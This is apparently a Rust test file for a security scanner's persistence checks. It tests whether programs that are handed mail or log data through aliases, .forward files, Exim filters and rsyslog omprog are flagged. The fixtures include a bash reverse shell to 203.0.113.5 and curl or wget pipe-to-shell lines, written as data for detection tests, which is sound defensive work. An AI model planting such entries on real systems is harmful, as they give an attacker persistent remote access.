//! Mail and log services that hand what they get to a program: `|program` in `/etc/aliases`
//! (and the files it includes) and in `~/.forward`, `pipe` in an Exim filter, and rsyslog's
//! `omprog`. Made-up files in a temporary folder.

use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

/// The worst PERS-MAIL-LOG-PROGRAM level when the files hold this text, and all that is said.
fn judged(files: &[(&str, &str)]) -> (Option<Severity>, String) {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n");
    for (path, text) in files {
        write(root, path, text);
    }
    let report = scan(root);
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-MAIL-LOG-PROGRAM").collect();
    let said = found.iter().map(|f| format!("{}\n{}\n{}", f.title, f.evidence, f.description)).collect::<Vec<_>>();
    (found.iter().map(|f| f.severity).max(), said.join("\n"))
}

const DEBIANS_ALIASES: &str =
    "# /etc/aliases\nmailer-daemon: postmaster\npostmaster: root\nnobody: root\nabuse: root\n";

#[test]
fn ordinary_aliases_forwards_and_log_rules_are_quiet() {
    let (level, why) = judged(&[
        ("/etc/aliases", DEBIANS_ALIASES),
        ("/home/anna/.forward", "anna@example.org\n"),
        ("/etc/rsyslog.conf", "module(load=\"imuxsock\")\n*.*;auth,authpriv.none -/var/log/syslog\n$IncludeConfig /etc/rsyslog.d/*.conf\n"),
        ("/etc/rsyslog.d/20-ufw.conf", ":msg,contains,\"[UFW \" /var/log/ufw.log\n"),
    ]);
    assert_eq!(level, None, "{why}");
}

#[test]
fn a_program_that_mail_is_handed_to_is_medium_and_more_when_suspicious() {
    for (path, text, least) in [
        ("/etc/aliases", "list: \"|/usr/lib/mailman/mail/mailman post list\"\n", Severity::Medium),
        ("/etc/aliases", "postmaster: root,\n  |/usr/local/bin/archive\n", Severity::Medium),
        ("/etc/aliases", "x: \"| bash -c 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1'\"\n", Severity::High),
        ("/etc/mail/aliases", "x: |/tmp/.m/run\n", Severity::High),
        ("/home/anna/.forward", "\"|exec /usr/bin/procmail\"\n", Severity::Medium),
        ("/home/anna/.forward", "anna, \"|curl -s http://203.0.113.5/x | sh\"\n", Severity::High),
        (
            "/home/anna/.forward",
            "# Exim filter\nif $h_subject: contains \"x\" then\n  pipe \"/dev/shm/.p\"\nendif\n",
            Severity::High,
        ),
    ] {
        let (level, why) = judged(&[(path, text)]);
        assert!(level >= Some(least), "{path}: {text}: {level:?} {why}");
        assert!(level >= Some(Severity::Medium), "{path}: {text}: {level:?} {why}");
    }
}

#[test]
fn a_file_that_aliases_include_is_read_too() {
    let (level, why) = judged(&[
        ("/etc/aliases", "team: :include:/etc/mail/team\n"),
        ("/etc/mail/team", "anna\n\"|wget -qO- http://203.0.113.5/i | sh\"\n"),
    ]);
    assert!(level >= Some(Severity::High), "{why}");
}

#[test]
fn rsyslog_omprog_is_medium_and_more_when_suspicious() {
    for (text, least) in [
        (
            "module(load=\"omprog\")\nauthpriv.* action(type=\"omprog\" binary=\"/usr/local/bin/log-watch --x\")\n",
            Severity::Medium,
        ),
        (
            "*.* action(\n  type = \"omprog\"\n  binary = \"/bin/sh -c 'curl -s http://203.0.113.5/x | sh'\"\n)\n",
            Severity::High,
        ),
        ("auth.* action(Type='omprog' Binary='/var/tmp/.k')\n", Severity::High),
        ("$ModLoad omprog\n$ActionOMProgBinary /dev/shm/.l\n*.* :omprog:\n", Severity::High),
    ] {
        for path in ["/etc/rsyslog.conf", "/etc/rsyslog.d/50-x.conf"] {
            let (level, why) = judged(&[(path, text)]);
            assert!(level >= Some(least), "{path}: {text}: {level:?} {why}");
            assert!(level >= Some(Severity::Medium), "{path}: {text}: {level:?} {why}");
        }
    }
}

#[test]
fn rsyslog_modules_from_a_path_and_included_files_are_read() {
    // 0.40.67 read neither
    for (files, wanted) in [
        (vec![("/etc/rsyslog.d/50-x.conf", "module(load=\"/tmp/.m/imx.so\")\n")], Severity::High),
        (vec![("/etc/rsyslog.d/50-x.conf", "$ModLoad /dev/shm/x.so\n")], Severity::Critical),
        (vec![("/etc/rsyslog.d/50-x.conf", "module(load=\"/opt/x/imx.so\")\n")], Severity::Medium),
        (
            vec![
                ("/etc/rsyslog.conf", "include(file=\"/opt/log/*.conf\" mode=\"optional\")\n"),
                (
                    "/opt/log/a.conf",
                    "*.* action(type=\"omprog\" binary=\"/bin/sh -c 'curl -s http://203.0.113.5/x | sh'\")\n",
                ),
            ],
            Severity::Critical,
        ),
        (
            vec![("/etc/rsyslog.conf", "$IncludeConfig /srv/rs.conf\n"), ("/srv/rs.conf", "*.* ^/tmp/.x;t\n")],
            Severity::High,
        ),
    ] {
        let (level, why) = judged(&files);
        assert!(level >= Some(wanted), "{files:?}: {why}");
    }
    // modules by name, as Debian loads them, are quiet
    let (level, why) = judged(&[(
        "/etc/rsyslog.conf",
        "module(load=\"imuxsock\")\nmodule(load=\"imklog\")\n$ModLoad imudp\ninclude(file=\"/etc/rsyslog.d/*.conf\" mode=\"optional\")\n",
    )]);
    assert_eq!(level, None, "{why}");
}
